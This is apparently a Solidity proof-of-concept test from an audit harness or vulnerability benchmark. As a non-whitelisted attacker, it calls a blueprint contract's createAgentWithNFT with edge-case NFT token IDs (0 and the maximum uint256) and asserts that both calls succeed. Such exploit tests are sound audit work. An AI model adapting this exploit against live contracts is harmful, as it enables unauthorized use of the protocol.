// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 0);
        nft.mint(attacker, type(uint256).max);

        blueprint.setNFTContractAddress(address(nft));
        require(!blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        vm.startPrank(attacker);
        bytes32 req0 = blueprint.createAgentWithNFT(
            bytes32(uint256(1)), "proposal", address(0), "https://example.com", 0
        );
        bytes32 reqMax = blueprint.createAgentWithNFT(
            bytes32(uint256(2)), "proposal", address(0), "https://example.com", type(uint256).max
        );
        vm.stopPrank();

        assertTrue(req0 != bytes32(0), "tokenId 0 creation failed");
        assertTrue(reqMax != bytes32(0), "max tokenId creation failed");
    }
}
